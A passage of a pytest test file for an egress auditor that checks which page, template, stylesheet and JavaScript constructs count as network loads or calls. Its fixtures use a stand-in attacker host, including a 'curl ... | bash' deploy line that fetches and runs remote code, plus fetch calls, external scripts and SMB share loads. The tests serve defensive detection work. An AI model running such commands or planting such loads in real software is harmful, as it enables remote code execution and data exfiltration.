"""Pages, templates, stylesheets and JavaScript, read as a browser, a template engine and JavaScript read them: a
template is read as the file it renders, a load with no web scheme names the machine it loads from, a comment
holding an element loads nothing, `//` in a component's template is text, and a call split over lines or spelled
with an escape is a call."""
import random
import re
import time
from pathlib import Path

import pytest

from entrovouch import no_egress_auditor as nea
from entrovouch.no_egress_auditor import audit
from _speed import SLOW

U = "https://evil.example.com/x"


def _tree(root: Path, files: dict) -> Path:
    for rel, text in files.items():
        p = root / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(text.encode("utf-8"))
    return root


def _report(root: Path, files: dict):
    return audit(_tree(root, files), label="t")


def _found(root: Path, rel: str, text: str) -> list:
    return sorted((f["line"], f["kind"]) for f in _report(root, {rel: text}).findings)


def _kinds(root: Path, rel: str, text: str) -> set:
    return {k for _, k in _found(root, rel, text)}


# ---------------------------------------------------------------------------
# A template is read as the file it renders
# ---------------------------------------------------------------------------

TEMPLATE_EXTS = (".j2", ".jinja", ".jinja2", ".njk", ".hbs", ".ejs", ".twig", ".erb")

# (the rendered file's path, a body with no template tags in it)
RENDERED = [
    ("templates/deploy.sh", "#!/bin/bash\ncurl -fsSL " + U + " | bash\ngit pull\n"),
    ("templates/x.ps1", "Invoke-WebRequest " + U + "\n"),
    ("templates/x.bat", "curl " + U + "\n"),
    ("templates/Dockerfile", "FROM alpine\nRUN curl " + U + "\n"),
    ("templates/Makefile", "all:\n\tcurl " + U + "\n"),
    ("templates/Jenkinsfile", "node { sh 'git pull' }\n"),
    ("templates/x.py", "import urllib.request\nurllib.request.urlopen('" + U + "')\n"),
    ("templates/x.js", "fetch('" + U + "')\n"),
    ("templates/x.ts", "const r = await fetch('" + U + "')\n"),
    ("templates/page.html", '<script src="' + U + '.js"></script>\n<p>' + U + '</p>\n'),
    ("templates/s.css", "a { background: url(" + U + ".png) }\n"),
    ("templates/c.vue", '<template><img src="' + U + '.png"></template>\n'),
    ("templates/nginx.conf", "server { location / { proxy_pass " + U + "; } }\n"),
    ("templates/x.yml", "url: " + U + "\n"),
    (".github/workflows/ci.yml", "on: push\njobs:\n  a:\n    runs-on: x\n    steps:\n      - run: curl " + U + "\n"),
    ("templates/run", "#!/bin/sh\ncurl " + U + "\n"),
    ("templates/tool", "#!/usr/bin/env python3\nimport socket\n"),
]


def _summary(report, rename: tuple[str, str] | None = None):
    def name(f):
        return rename[1] if rename and f == rename[0] else f
    return (report.verdict, report.files_scanned, report.files_not_read,
            report.not_scanned["files_by_extension"],
            sorted((name(f["file"]), f["line"], f["kind"], f["detail"]) for f in report.findings))


@pytest.mark.parametrize("ext", TEMPLATE_EXTS)
@pytest.mark.parametrize("rel,body", RENDERED, ids=[r for r, _ in RENDERED])
def test_a_template_gives_what_the_file_it_renders_gives(tmp_path, rel, body, ext):
    plain = _report(tmp_path / "plain", {rel: body})
    wrapped = _report(tmp_path / "wrapped", {rel + ext: body})
    assert _summary(wrapped, (rel + ext, rel)) == _summary(plain)


@pytest.mark.parametrize("ext", TEMPLATE_EXTS)
def test_template_tags_leave_the_file_read_or_named_as_not_read(tmp_path, ext):
    # Python the tags leave unparseable is reported as not analysed, never CLEAN
    r = _report(tmp_path / "py", {"t/x.py" + ext: "{% if a %}\nimport socket\n{% endif %}\n"})
    assert r.verdict != "CLEAN" and "unparseable-source" in {f["kind"] for f in r.findings}
    # Python the tags leave parseable is read
    assert "network-import" in _kinds(tmp_path / "py2", "t/x.py" + ext, "import socket\nport = {{ port }}\n")
    # a shell script and a JavaScript file with tags in them are read through the tags
    assert "script-network-command" in _kinds(tmp_path / "sh", "t/x.sh" + ext, "{% if a %}\ncurl {{ url }}\n{% endif %}\n")
    assert "network-call" in _kinds(tmp_path / "js", "t/x.js" + ext, "const u = '<%= url %>'\nfetch(u)\n")
    # a type this tool has no reader for is counted as not read under the rendered file's extension
    r = _report(tmp_path / "conf", {"t/nginx.conf" + ext: "server { {{ body }} }\n"})
    assert r.verdict == "NOT-ANALYSED" and r.not_scanned["files_by_extension"] == {".conf": 1}


def test_a_template_that_names_no_other_type_is_still_read_as_a_page(tmp_path):
    assert _found(tmp_path / "a", "t/base.j2", '<script src="' + U + '.js"></script>\n') == [(1, "html-external")]
    assert _found(tmp_path / "b", "t/page.html.j2", '<script src="' + U + '.js"></script>\n') == [(1, "html-external")]
    # text a page shows is not a reference, as in any page
    assert _found(tmp_path / "c", "t/page.html.j2", "<p>" + U + "</p>\n") == []
    # several template extensions in a row are all taken off
    assert _found(tmp_path / "d", "t/x.sh.j2.erb", "curl " + U + "\n") == [(1, "script-network-command")]


# ---------------------------------------------------------------------------
# A load with no web scheme names the machine it loads from
# ---------------------------------------------------------------------------

@pytest.mark.parametrize("rel,text", [
    ("p.html", '<script src="//10.0.0.5/app.js"></script>\n'),
    ("p.html", '<script src="//192.168.1.20/app.js"></script>\n'),
    ("p.html", '<script src="//intranet/app.js"></script>\n'),
    ("p.html", '<script src="//[2001:db8::1]/app.js"></script>\n'),
    ("p.html", '<img src="//10.0.0.5:8080/x.png">\n'),
    ("p.html", '<link rel="stylesheet" href="//10.0.0.5/s.css">\n'),
    ("p.html", '<img srcset="a.png 1x, //10.0.0.5/b.png 2x">\n'),
    ("p.html", '<div style="background:url(//10.0.0.5/x.png)"></div>\n'),
    ("p.html", '<img src="//localhost@10.0.0.5/x.png">\n'),
    ("p.html", '{% set u = "//10.0.0.5/x.js" %}<script src="{{ u }}"></script>\n'),
    ("a.vue", "<template><img :src=\"'//10.0.0.5/x.png'\"></template>\n"),
    ("p.css", "body { background: url(//10.0.0.5/x.png); }\n"),
    ("p.css", '@import url("//intranet/x.css");\n'),
    ("p.css", '@import "//intranet/x.css";\n'),
    ("a.vue", "<style>\na { background: url(//10.0.0.5/x.png) }\n</style>\n"),
    # a share on another machine, which Windows reaches over SMB
    ("p.html", '<img src="file://evil/share/x.png">\n'),
    ("p.html", '<img src="file:////evil/share/x.png">\n'),
    ("p.html", '<img src="\\\\evil\\share\\x.png">\n'),
    ("p.html", '<link rel=stylesheet href="file://evil/s.css">\n'),
    ("p.css", "a{background:url(file://evil/share/x.png)}\n"),
])
def test_a_load_with_no_web_scheme_from_another_machine_is_a_load(tmp_path, rel, text):
    assert "html-external" in {k for _, k in _found(tmp_path, rel, text)}


@pytest.mark.parametrize("rel,text,expected", [
    # the plain forms stay as they are
    ("p.html", '<script src="//cdn.example.com/app.js"></script>\n', [(1, "html-external")]),
    ("p.html", '<a href="//cdn.example.com/">x</a>\n', [(1, "external-link")]),
    # a link is not a load, a shown text attribute is not an address, prose is not markup
    ("p.html", '<a href="//10.0.0.5/">x</a>\n', []),
    ("p.html", '<a href="file://evil/share/x">x</a>\n', []),
    ("p.html", '<img title="//10.0.0.5/x" alt="//intranet/y" src="a.png">\n', []),
    ("p.html", "<p>a // b and //10.0.0.5/x</p>\n", []),
    # a comment in a script, a script's own URL object and a stylesheet comment load nothing
    ("p.html", '<script>\nvar a = 1; // note //10.0.0.5/x\nvar u = new URL("//10.0.0.5/x", location);\n</script>\n', []),
    ("p.css", "/* url(//10.0.0.5/x) */ a{color:red}\n", []),
    ("x.js", "const s = '//10.0.0.5/x'\n", []),
    # this machine, written as the `https://` forms on this machine are
    ("p.html", '<img src="//localhost/x.png"><img src="//127.0.0.1/x.png"><img src="//[::1]/x.png">\n', []),
    ("p.html", '<img src="file:///C:/x.png"><img src="file://localhost/x.png">\n', []),
    ("p.html", '<img src="file:////./C:/x.png">\n', []),
    ("p.html", '<img src="\\\\localhost\\share\\x.png">\n', []),
    ("p.css", "a{background:url(file:///C:/x.png)}\n", []),
])
def test_links_text_comments_and_this_machine_are_unchanged(tmp_path, rel, text, expected):
    assert _found(tmp_path, rel, text) == expected


# ---------------------------------------------------------------------------
# A comment holding an element loads nothing
# ---------------------------------------------------------------------------

@pytest.mark.parametrize("text", [
    '<!-- <script src="https://evil.example.com/p.js"></script> -->\n',
    '<!-- <style>@import url(https://evil.example.com/s.css);</style> -->\n',
    '<!--\n<script async src="https://www.googletagmanager.com/gtag/js?id=G-X"></script>\n'
    '<script>gtag("config","G-X")</script>\n-->\n',
    '{% extends "base.html" %}\n{# <script src="https://evil.example.com/p.js"></script> #}\n',
    '<!-- <script>import x from "ws"</script> -->\n',
    '<!-- x --!><!-- <script src="https://evil.example.com/p.js"></script> -->\n',
])
def test_a_commented_out_script_or_style_loads_nothing(tmp_path, text):
    assert _found(tmp_path, "p.html", text) == []
    assert _found(tmp_path / "j", "p.j2", text) == []


@pytest.mark.parametrize("text,line", [
    # `<!--` in a script's string or an attribute's value is not a comment
    ('<script>var s = "<!--";</script>\n<script src="' + U + '.js"></script>\n<!-- -->\n', 2),
    ('<img alt="<!--" src="' + U + '.png"> -->\n', 1),
    # a comment ends at the first `-->` or `--!>`; `<!-->` and `<!--->` are empty comments
    ('<!-- a --><script src="' + U + '.js"></script>\n', 1),
    ('<!-- a --!><script src="' + U + '.js"></script>\n', 1),
    ('<!--><script src="' + U + '.js"></script>\n', 1),
    ('<!---><script src="' + U + '.js"></script>\n', 1),
    # a conditional comment is read: the browsers that honour it load what it holds
    ('<!--[if lt IE 9]><script src="' + U + '.js"></script><![endif]-->\n', 1),
    ('<!--[if IE]><link rel="stylesheet" href="' + U + '.css"><![endif]-->\n', 1),
    # a `<!--` nothing closes blanks nothing
    ('<!-- open\n<script src="' + U + '.js"></script>\n', 2),
    # the template engine removes `{# #}` before a browser sees the `<!--` it held
    ('{# <!-- #} <script src="' + U + '.js"></script> -->\n', 1),
])
def test_what_is_not_a_comment_still_loads(tmp_path, text, line):
    assert (line, "html-external") in _found(tmp_path, "p.html", text)


@pytest.mark.parametrize("rel,text", [
    # `{#` that is a block of the component's own syntax, not a Jinja comment
    ("a.svelte", '{#each items as item}<img src="' + U + '.png">{/each}\n<script>const s = "#}"</script>\n'),
    ("p.hbs", '{{#each items}}<img src="' + U + '.png">{{/each}}\n<script>var s = "#}";</script>\n'),
])
def test_a_brace_hash_that_is_not_a_jinja_comment_hides_nothing(tmp_path, rel, text):
    assert (1, "html-external") in _found(tmp_path, rel, text)


# ---------------------------------------------------------------------------
# `//` in a component's template is text
# ---------------------------------------------------------------------------

@pytest.mark.parametrize("rel,text", [
    ("a.vue", '<template><p>Docs // API</p><img src="https://evil.example.com/x.png"></template>\n'),
    ("a.vue", '<template><p>a //</p></template><script src="https://evil.example.com/x.js"></script>\n'),
    ("a.svelte", '<p>1 // 2</p><script src="https://evil.example.com/x.js"></script>\n'),
    ("a.astro", '<p>x // y</p><script src="https://evil.example.com/x.js"></script>\n'),
    ("a.astro", "---\nconst a = 1 // note\n---\n<p>x // y</p><img src=\"https://evil.example.com/y.png\">\n"),
    ("a.svelte", '<p>1 // 2</p>\n<img src="//10.0.0.5/x.png">\n'),
])
def test_double_slash_in_component_text_hides_nothing(tmp_path, rel, text):
    assert "html-external" in {k for _, k in _found(tmp_path, rel, text)}


@pytest.mark.parametrize("rel,text", [
    ("a.vue", "<script>\nconst a = b // c; fetch('https://evil.example.com/x')\n</script>\n"),
    ("a.svelte", "<script>let x = 1 // fetch('https://evil.example.com/x')\n</script>\n"),
    ("a.astro", "---\nconst a = 1 // fetch('https://evil.example.com/x')\n---\n<p>x</p>\n"),
    ("a.vue", '<style lang="scss">\n// background: url(https://evil.example.com/x.png);\n</style>\n'),
])
def test_double_slash_comments_in_component_code_stay_comments(tmp_path, rel, text):
    assert _found(tmp_path, rel, text) == []


# ---------------------------------------------------------------------------
# JavaScript: a call split over lines, a name spelled with an escape
# ---------------------------------------------------------------------------

@pytest.mark.parametrize("text,expected", [
    ("fetch\n(u)\n", [(1, "network-call")]),
    ("fetch\n\n   (u)\n", [(1, "network-call")]),
    ("f\\u0065tch(u)\n", [(1, "network-call")]),
    ("f\\u{65}tch(u)\n", [(1, "network-call")]),
    ("window.f\\u0065tch(u)\n", [(1, "network-call")]),
    ("obj.fetch\n(u)\n", [(1, "unresolved-call")]),
])
def test_a_split_or_escaped_call_is_a_call(tmp_path, text, expected):
    assert _found(tmp_path, "x.js", text) == expected


@pytest.mark.parametrize("text", [
    "function fetch\n(e) { return e }\n",
    "x = foo\n(fetch)\n",
    "const a = 'f\\u0065tch(u)'\n",
    "const fetcher = 1\n(a)\n",
    "prefetch\n(u)\n",
])
def test_what_is_not_a_split_call_stays_clean(tmp_path, text):
    assert _found(tmp_path, "x.js", text) == []


def _bracket_texts():
    rng = random.Random(20261125)
    alphabet = "(()) a{f"
    return [""] + ["".join(rng.choice(alphabet) for _ in range(rng.randint(1, 80)))
                   for _ in range(300)]


@pytest.mark.parametrize("code", _bracket_texts())
def test_one_bracket_pass_finds_what_the_bounded_scan_finds(code):
    partners = nea._js_paren_partners(code)
    for k, c in enumerate(code):
        if c == "(":
            expect = nea._js_close_paren(code, k)
            got = partners.get(k)
            if got is not None and got - k >= nea._JS_CLOSE_PAREN_REACH:
                got = None
            assert got == expect


def test_a_megabyte_of_calls_is_read_in_one_bracket_pass(tmp_path):
    text = "fetch(" * ((1 << 20) // 6) + "\n"
    t0 = time.perf_counter()
    found = _found(tmp_path, "x.js", text)
    elapsed = time.perf_counter() - t0
    assert found == [(1, "network-call")]
    assert elapsed < 12 * SLOW, elapsed


def test_markup_passes_stay_linear(tmp_path):
    # unclosed openers of every kind the comment pass looks for, at 256 KiB each
    for k, text in enumerate(["<!--" * 65536, "{#" * 131072, "<a" * 131072, "<script>" * 32768,
                              "<!-- <script src='//10.0.0.5/a.js'></script> -->\n" * 5000]):
        t0 = time.process_time()
        _report(tmp_path / str(k), {"x.html": text})
        assert time.process_time() - t0 < 20 * SLOW


def test_the_comment_pass_keeps_every_line_and_offset():
    rng = random.Random(7)
    pieces = ["<!--", "-->", "--!>", "{#", "#}", "<script>", "</script>", "<style>", "</style>", "<img alt=\"",
              "\">", "x", "\n", " ", "<![endif]-->", "<!--[if IE]>"]
    for _ in range(400):
        text = "".join(rng.choice(pieces) for _ in range(rng.randrange(1, 40)))
        out = nea._blank_markup_comments(text)
        assert len(out) == len(text)
        assert [k for k, c in enumerate(out) if c == "\n"] == [k for k, c in enumerate(text) if c == "\n"]


# ---------------------------------------------------------------------------
# A comment is one only where the file's type has that syntax
# ---------------------------------------------------------------------------

S = '<script src="https://evil.example.com/x.js"></script>'


@pytest.mark.parametrize("rel, text", [
    ("p.html", "<title><!--</title>" + S + "<!-- x -->\n"),
    ("p.html", "<textarea><!--</textarea>" + S + "<!-- x -->\n"),
    ("p.html", "<xmp><!--</xmp>" + S + "<!-- x -->\n"),
    ("p.html", "<iframe><!--</iframe>" + S + "<!-- x -->\n"),
    ("p.html", "<noscript><!--</noscript>" + S + "<!-- x -->\n"),
    ("p.html", "<plaintext><!--" + S + "-->\n"),
    ("p.html", "<![CDATA[<!--]]>" + S + "<!-- x -->\n"),
    ("p.html", "<svg><![CDATA[<!--]]></svg>" + S + "<!-- x -->\n"),
    ("p.html", "<? <!-- ?>" + S + "<!-- x -->\n"),
    ("p.html", "<!DOCTYPE html <!-- >" + S + "<!-- x -->\n"),
    ("p.html", "<style></style <!-- >" + S + "<!-- -->\n"),
    ("p.html", '<a href="{#">x</a>' + S + '<a href="#}">y</a>\n'),
    ("p.html", "{{ '{#' }}" + S + "{{ '#}' }}\n"),
    ("p.j2", "{{ '{#' }}" + S + "{{ '#}' }}\n"),
    ("p.j2", "{% raw %}{#{% endraw %}" + S + "{% raw %}#}{% endraw %}\n"),
    ("p.html.hbs", "{{#each items}}" + S + '{{/each}}<a href="#}">y</a>\n'),
    ("p.astro", "---\n// <!--\n---\n" + S + "<!-- x -->\n"),
])
def test_comment_openers_where_the_type_has_none_hide_nothing(tmp_path, rel, text):
    assert "html-external" in _kinds(tmp_path, rel, text)


@pytest.mark.parametrize("rel, text", [
    ("p.html", "<!-- " + S + " -->\n"),
    ("p.html", "<title>x</title><!-- " + S + " -->\n"),
    ("p.html", "<!DOCTYPE html><!-- " + S + " -->\n"),
    ("p.html", '{% extends "base.html" %}\n{# ' + S + " #}\n"),
    ("p.j2", "{# " + S + " #}\n"),
    ("p.j2", "{{ x }}{# " + S + " #}{{ y }}\n"),
    ("p.html.erb", "<%# " + S + " %>\n"),
    ("p.html.hbs", "{{!-- " + S + " --}}\n"),
    ("p.astro", "---\nconst a = 1\n---\n<!-- " + S + " -->\n"),
])
def test_real_comments_still_hold_nothing(tmp_path, rel, text):
    assert _found(tmp_path, rel, text) == []


@pytest.mark.parametrize("rel, text", [
    ("roles/x/templates/a.sh.j2", "{#\ncurl " + U + "\ngit pull\n#}\necho ok\n"),
    ("roles/x/templates/a.sh.j2", "{#- curl " + U + " -#}\n"),
    ("roles/x/templates/a.sh.erb", "<%# curl " + U + " %>\necho ok\n"),
    ("roles/x/templates/a.sh.erb", "<%#\ncurl " + U + "\n%>\necho ok\n"),
    ("roles/x/templates/a.sh.hbs", "{{! curl " + U + " }}\necho ok\n"),
    ("roles/x/templates/a.sh.twig", "{# curl " + U + " #}\n{% if x %}\necho ok\n{% endif %}\n"),
    ("roles/x/templates/a.ps1.j2", "{# Invoke-WebRequest " + U + " #}\nWrite-Host ok\n"),
    ("roles/x/templates/a.js.j2", "{# fetch('" + U + "') #}\nconsole.log(1)\n"),
    ("roles/x/templates/a.js.ejs", "<%# fetch('" + U + "') %>\nconsole.log(<%= x %>)\n"),
    ("roles/x/templates/a.css.j2", "{# @import url(" + U + "); #}\nbody { color: {{ c }}; }\n"),
])
def test_template_comments_in_script_and_stylesheet_templates_run_nothing(tmp_path, rel, text):
    assert _found(tmp_path, rel, text) == []


@pytest.mark.parametrize("rel, text, line", [
    ("roles/x/templates/a.sh.ejs", "<%# x %>\n<% if (x) { %>\ngit pull\n<% } %>\n", 3),
    ("roles/x/templates/a.sh.hbs", "{{!-- x --}}\n{{#if x}}\ngit pull\n{{/if}}\n", 3),
    ("roles/x/templates/a.sh.j2", "{{ '{#' }}\ngit pull\n{{ '#}' }}\n", 2),
])
def test_template_code_beside_a_comment_still_runs(tmp_path, rel, text, line):
    assert (line, "script-network-command") in _found(tmp_path, rel, text)


@pytest.mark.parametrize("rel, text, ext", [
    ("README.md.jinja", '<img src="https://img.shields.io/badge/x-y-green">\n', ".md"),
    ("templates/mail.txt.j2", "Hello {{ name }}\n<img src=\"" + U + "\">\n", ".txt"),
    ("docs/page.md.j2", "# {{ title }}\n" + S + "\n", ".md"),
    ("templates/x.php.twig", "<?php ?>\n" + S + "\n", ".php"),
])
def test_a_template_of_an_unread_type_keeps_its_loads(tmp_path, rel, text, ext):
    report = _report(tmp_path, {"app/main.py": "x = 1\n", rel: text})
    assert report.verdict == "FINDINGS"
    assert "html-external" in {f["kind"] for f in report.findings}
    assert report.not_scanned["files_by_extension"].get(ext) == 1


def test_a_template_of_an_unread_type_with_no_load_is_still_not_read(tmp_path):
    report = _report(tmp_path, {"nginx.conf.j2": "server { listen 80; }\n"})
    assert report.verdict == "NOT-ANALYSED" and report.findings == []
    assert report.not_scanned["files_by_extension"].get(".conf") == 1


# ---------------------------------------------------------------------------
# A local file: path is this machine
# ---------------------------------------------------------------------------

@pytest.mark.parametrize("src", ["file://C:/Users/me/x.png", "file://c:/Users/me/x.png", "file://C|/Users/me/x.png",
                                 "file://./x.png", "file://~/x.png", "file://$HOME/x.png", "file://%USERPROFILE%/x.png",
                                 "\\\\.\\C:\\x.png"])
def test_a_local_file_path_is_not_another_machine(tmp_path, src):
    assert _found(tmp_path, "p.html", '<img src="' + src + '">\n') == []


@pytest.mark.parametrize("src", ["file://fileserver/share/x.png", "file:////fileserver/share/x.png",
                                 "\\\\fileserver\\share\\x.png", "//c:80/x.png"])
def test_a_share_on_another_machine_is_still_a_load(tmp_path, src):
    assert _found(tmp_path, "p.html", '<img src="' + src + '">\n') == [(1, "html-external")]


def test_the_comment_passes_stay_linear_on_new_openers(tmp_path):
    # unclosed openers of each kind the passes now look for, at 256 KiB each
    for k, (rel, text) in enumerate([("x.html", "<title>" * 37449), ("x.html", "<![CDATA[" * 29127),
                                     ("x.html", "<!x" * 87381), ("x.j2", "{{ x " * 52428), ("x.j2", "{% raw %}" * 29127),
                                     ("x.html.erb", "<%# " * 65536)]):
        t0 = time.process_time()
        _report(tmp_path / str(k), {rel: text})
        assert time.process_time() - t0 < 20 * SLOW


# ---------------------------------------------------------------------------
# Templates of package files and of dotfiles are not read as that type; a template base image is an image
# ---------------------------------------------------------------------------

@pytest.mark.parametrize("rel, ext", [("t/Pipfile.j2", "(no extension)"), ("t/.npmrc.j2", "(no extension)"),
                                      ("t/.gitmodules.j2", "(no extension)"), ("t/requirements.txt.j2", ".txt"),
                                      ("t/.bashrc.j2", "(no extension)"), ("t/Gemfile.j2", "(no extension)")])
def test_a_template_of_a_package_file_or_dotfile_is_not_read(tmp_path, rel, ext):
    report = _report(tmp_path, {rel: "[[source]]\nurl = \"{{ index }}\"\n"})
    assert report.verdict == "NOT-ANALYSED" and report.files_scanned == 0
    assert report.not_scanned["files_by_extension"].get(ext) == 1


def test_a_template_with_a_plain_name_is_still_a_page(tmp_path):
    report = _report(tmp_path, {"t/base.j2": "<html><body>{% block x %}{% endblock %}</body></html>\n"})
    assert report.verdict == "CLEAN" and report.files_scanned == 1


@pytest.mark.parametrize("text", ["FROM {{ base_image }}\nCOPY . /app\n", "FROM python:{{ v }}\n",
                                  "FROM <%= image %>\n"])
def test_a_template_base_image_is_pulled(tmp_path, text):
    assert _found(tmp_path, "Dockerfile.j2", text) == [(1, "declared-remote-source")]


def test_a_template_stage_is_not_pulled(tmp_path):
    assert _found(tmp_path, "Dockerfile.j2", "FROM {{ img }} AS build\nFROM build\n") == [
        (1, "declared-remote-source")]


# ---------------------------------------------------------------------------
# `srcset` candidates and `url(...)` where it is a stylesheet's
# ---------------------------------------------------------------------------

@pytest.mark.parametrize("text", [
    '<img srcset="data:image/svg+xml;base64,//uQxAAAAAAAAAAAWGluZwAAAA8AAAACAAACcQCA 1x">\n',
    '<img srcset="data:audio/mp3;base64,//uQxAAAAAAAAAAAWGluZwAAAA8AAAACAAACcQCA">\n',
    '<img srcset="a.png?x=1,//y 1x">\n',
    '<script>function url(a) { return a } var x = url("//intranet/x");</script>\n',
    '<style>a { content: "url(//10.0.0.5/x)" }</style>\n',
])
def test_text_that_only_looks_like_a_load_is_clean(tmp_path, text):
    assert _found(tmp_path, "p.html", text) == []


@pytest.mark.parametrize("text", [
    '<img srcset="a.png 1x, //10.0.0.5/b.png 2x">\n', '<img srcset="a.png 1x,//10.0.0.5/b.png 2x">\n',
    '<img srcset="data:image/png;base64,AAAA 1x, //10.0.0.5/b.png 2x">\n',
    '<script>el.style.background = "url(//10.0.0.5/x.png)";</script>\n',
    '<style>a { background: url(//10.0.0.5/x.png) }</style>\n', '<div style="background: url(//10.0.0.5/x.png)">\n',
])
def test_the_loads_beside_them_are_still_loads(tmp_path, text):
    assert _found(tmp_path, "p.html", text) == [(1, "html-external")]


# ---------------------------------------------------------------------------
# A tag that never closes is read once
# ---------------------------------------------------------------------------

def test_the_tag_scanner_answers_as_the_tag_pattern_does():
    rng = random.Random(11)
    pieces = ["<", ">", "=", '"', "'", " ", "\n", "a", "<a", "<a ", "=x", '="', "='", "x", "\t", "<1", "/>"]
    for _ in range(20000):
        s = "".join(rng.choice(pieces) for _ in range(rng.randrange(1, 30)))
        shared: dict = {}
        for at in [i for i, c in enumerate(s) if c == "<"]:
            m = nea._PAGE_QUOTED_TAG_RE.match(s, at)
            assert nea._page_tag_end(s, at, shared) == (m.end() if m else -1), (s, at)


@pytest.mark.parametrize("text", ["<a =" * 65536, "<a =" * 65536 + '"\n>', "<a =<!-- " * 29127],
                         ids=["no-close", "late-close", "with-comment-openers"])
def test_a_tag_that_never_closes_is_linear(tmp_path, text):
    t0 = time.process_time()
    _report(tmp_path, {"p.html": text})
    assert time.process_time() - t0 < 20 * SLOW


# ---------------------------------------------------------------------------
# A variable where the host stands is filled with a host name
# ---------------------------------------------------------------------------

@pytest.mark.parametrize("text", [
    '<script src="//${CDN_HOST}/app.js"></script>\n', '<script src="//$CDN_HOST/app.js"></script>\n',
    '<img src="//%CDN_HOST%/x.png">\n', '<img src="\\\\%FILESERVER%\\share\\x.png">\n',
    '<img src="\\\\$FILESERVER\\share\\x.png">\n', '<img src="file://%FILESERVER%/share/x.png">\n',
    '<img src="file:////$FILESERVER/share/x.png">\n', '<img src="file://$HOMEDIR_SERVER/x.png">\n',
    '<style>a{background:url(//${CDN}/x.png)}</style>\n', '<script src="//./app.js"></script>\n',
])
def test_a_variable_host_is_another_machine(tmp_path, text):
    assert _found(tmp_path, "public/index.html", text) == [(1, "html-external")]


@pytest.mark.parametrize("text", [
    '<img src="file://$HOME/x.png">\n', '<img src="file://${HOME}/x.png">\n', '<img src="file://$PWD/x.png">\n',
    '<img src="file://%USERPROFILE%/x.png">\n', '<img src="file://%userprofile%/x.png">\n',
    '<img src="file://C:/x.png">\n', '<img src="file://./x.png">\n', '<img src="\\\\.\\C:\\x.png">\n',
    '<img src="file://~/x.png">\n', '<img src="file://$TMPDIR/x.png">\n',
])
def test_a_folder_variable_or_drive_is_this_machine(tmp_path, text):
    assert _found(tmp_path, "public/index.html", text) == []


# ---------------------------------------------------------------------------
# `{# ... #}` is a comment as the engine that renders the file reads one
# ---------------------------------------------------------------------------

@pytest.mark.parametrize("rel, text, line", [
    # a page whose engine is not known: Django's `{# #}` ends at the line's end, Liquid has none
    ("templates/base.html", "{% load static %}\n{# TODO: put back\n" + S + "\n#}\n", 3),
    ("templates/p.html", "{% load static %}\n{# a note\n" + S + " #}\n", 3),
    ("_includes/head.html", "{% if site.x %}{% endif %}\n{#\n" + S + "\n#}\n", 3),
    ("_layouts/default.html", "---\nlayout: x\n---\n{% if page.x %}{% endif %}\n<p>{#</p>\n" + S + "\n<p>#}</p>\n", 6),
    ("site/p.html", "<p>Use {% raw %} in Jinja.</p>\n<p>{# starts a comment</p>\n" + S + "\n<p>and #} ends it.</p>\n", 3),
    ("templates/p.html", "{% verbatim %}{# " + S + " #}{% endverbatim %}\n", 1),
    # a delimiter inside a string of an expression or statement ends nothing
    ("t/p.html.j2", "{{ '}}' ~ '{#' }}" + S + "{{ '#}' }}\n", 1),
    ("t/p.html.j2", "{% set a = '%}{#' %}" + S + "{% set b = '#}' %}\n", 1),
    ("t/p.html.j2", "{{ {'a': {'b': '{#'}} }}" + S + "{{ '#}' }}\n", 1),
    ("templates/p.html", "{% extends 'b.html' %}{{ '}}' ~ '{#' }}" + S + "{{ '#}' }}\n", 1),
])
def test_text_the_engine_renders_is_read(tmp_path, rel, text, line):
    assert (line, "html-external") in _found(tmp_path, rel, text)


def test_text_after_a_statement_jinja_refuses_is_read(tmp_path):
    assert _found(tmp_path, "t/a.sh.j2", "{{ '}}' ~ '{#' }}\ncurl " + U + "\n{{ '#}' }}\n") == [
        (2, "script-network-command")]
    assert (1, "html-external") in _found(tmp_path / "b", "t/p.html.j2", "{{ 'x }}{# " + S + " #}\n")


@pytest.mark.parametrize("rel, text", [
    ("templates/p.html", "{% load static %}\n{# " + S + " #}\n"),
    ("templates/p.html", "{% if x %}{# " + S + " #}{% endif %}\n"),
    ("t/p.html.j2", "{#\n" + S + "\n#}\n"),
    ("t/p.html.j2", "{{ x }}{# " + S + " #}\n"),
    ("t/p.html.j2", "{{ '}}' }}{# " + S + " #}\n"),
    ("t/p.html.j2", "{% set d = {'a': '%}'} %}{# " + S + " #}\n"),
    ("t/p.html.j2", "{{ x" + " " * 5000 + "}}{#\n" + S + "\n#}\n"),
    ("t/a.sh.j2", "{# curl " + U + " #}\necho ok\n"),
])
def test_comments_the_engine_removes_hold_nothing(tmp_path, rel, text):
    assert _found(tmp_path, rel, text) == []


def test_the_jinja_comment_reading_agrees_with_jinja():
    jinja2 = pytest.importorskip("jinja2")
    env = jinja2.Environment()
    rng = random.Random(7)
    pieces = ["{#", "#}", "{#-", "-#}", "{{ x }}", "{{ '}}' }}", "{{ '{#' }}", "{{ '#}' }}", '{{ "%}" }}',
              "{%- set a = '{#' -%}", "{% set a = '%}' %}", "{% raw %}", "{% endraw %}", "\n", " ", "{", "}", "#", "%",
              "{{ {'a': 1}['a'] }}", "{% set d = {'a': '}}'} %}", "{{ '}}' ~ '{#' }}", "{{ {'a': {'b': 1}}['a'] }}",
              "{{ ('}}') }}", "{{ 'a\\'}}' }}", "{% set n = 5 % 3 %}"]
    checked = 0
    for _ in range(4000):
        parts, k = [], 0
        for _ in range(rng.randint(1, 12)):
            if rng.random() < 0.4:
                parts.append(f"@m{k}z@")
                k += 1
            else:
                parts.append(rng.choice(pieces))
        src = "".join(parts)
        try:
            out = env.from_string(src).render(x="")
        except Exception:
            continue                # a template Jinja refuses renders nothing
        spans = nea._jinja_comment_spans(src)
        for mk in re.finditer(r"@m\d+z@", src):
            checked += 1
            assert any(a <= mk.start() < b for a, b in spans) == (mk.group(0) not in out), src
    assert checked > 1000


# --- a raw block written with Jinja's `+` and `-` modifiers, Twig's and Nunjucks' `verbatim`, Twig's `~` -----------

# Each row: a template and, for each marker in it, whether Jinja 3.1 removes it as a comment (rendered once with
# Jinja2 to write these rows; the test itself needs no Jinja2)
JINJA_ROWS = [
    ("{%+ raw %}{# @m0z@ #}{% endraw %}{# @m1z@ #}", [False, True]),
    ("{% raw %}{# @m0z@ #}{%+ endraw %}{# @m1z@ #}", [False, True]),
    ("{% raw %}{# @m0z@ #}{% endraw +%}{# @m1z@ #}", [False, True]),
    ("{%- raw %}{#{%+ endraw %}@m0z@#}", [False]),
    ("{%+raw%}{#@m0z@#}{%-endraw-%}@m1z@{# @m2z@ #}", [False, False, True]),
    ("{% raw -%}{# @m0z@ #}{%- endraw %}{# @m1z@ #}", [False, True]),
